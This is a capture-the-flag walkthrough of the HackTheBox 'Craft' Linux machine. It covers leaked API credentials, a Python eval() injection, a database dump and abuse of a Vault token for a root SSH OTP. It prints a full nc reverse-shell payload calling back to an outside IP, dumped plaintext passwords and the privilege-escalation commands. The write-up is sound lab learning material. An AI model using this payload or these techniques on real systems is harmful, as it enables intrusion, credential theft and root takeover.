---
title: "Hackthebox Craft Walkthrough"
description: "Hackthebox Craft Walkthrough"
date: 2026-11-08 10:25:10 +0530
categories: [Walkthrough]
tags: [hackthebox,Craft,Walkthrough,Linux]
image :
    path : /assets/img/craft/banner.png
---

- Craft is a Linux Medium Level Machine . a Gogs repo leaks API creds and shows an `eval()` on the brew ABV field , which i turn into RCE inside the API container , dump the database to get gilfoyle's creds , recover his SSH key from the repo , and finally use his HashiCorp Vault token to generate a root SSH OTP .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows an HTTPS site on `craft.htb` and a Gogs SSH on 6022 .

```
$ nmap -sC -sV -p- 10.129.244.254 --min-rate=5000 -oN craft.nmap

22/tcp   open  ssh      OpenSSH 7.4p1
443/tcp  open  ssl/http nginx 1.15.8 (craft.htb)
6022/tcp open  ssh      Golang x/crypto/ssh server
```

- the site links to `api.craft.htb` and a Gogs instance at `gogs.craft.htb` . browsing the craft-api repo , a commit shows test creds for the API and a brew-creation endpoint .

![](/assets/img/craft/20260218222658.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the brew POST endpoint runs `eval('%s > 1' % request.json['abv'])` to "validate" the ABV — a straight Python injection . i grab a token with the leaked dinesh creds and send an abv that spawns a reverse shell .

![](/assets/img/craft/20260218223411.png)

```
"abv": "__import__('os').system('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.16.61 1234 >/tmp/f')"
```

- that lands me as root inside the API container ( Alpine ) . the app's `settings.py` has the MySQL creds , so i reuse the project's own `dbtest.py` to query the database and dump the users table .

```
/opt/app # python .dbtest.py "SELECT * from user"
dinesh:4aUh0A8PbVJxgd  ebachman:llJ77D8QFkLPQB  gilfoyle:ZEU3N8WNM2rh4T
```

- gilfoyle's Gogs repo has his private SSH key , and his database password is the key's passphrase , so i SSH in as gilfoyle for user.txt .

```
$ ssh gilfoyle@10.129.244.254 -i id_rsa
gilfoyle@craft:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- in gilfoyle's home there's a `.vault-token` and the Vault config shows an SSH secrets backend with a `root_otp` role . that role issues one-time passwords for SSH as root to any host .

```
vault write ssh/roles/root_otp key_type=otp default_user=root cidr_list=0.0.0.0/0
```

- so i ask Vault for a root OTP and use it as the SSH password to log straight in as root .

```
gilfoyle@craft:~$ vault ssh -role root_otp -mode otp root@10.129.244.254
OTP for the session is: ef3e964e-...
root@craft:~# cat /root/root.txt
```

- Craft done . a Gogs repo leaking API creds and an `eval()` injection for RCE , a database dump and repo SSH key to reach gilfoyle , and his Vault token abused to mint a root SSH OTP .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
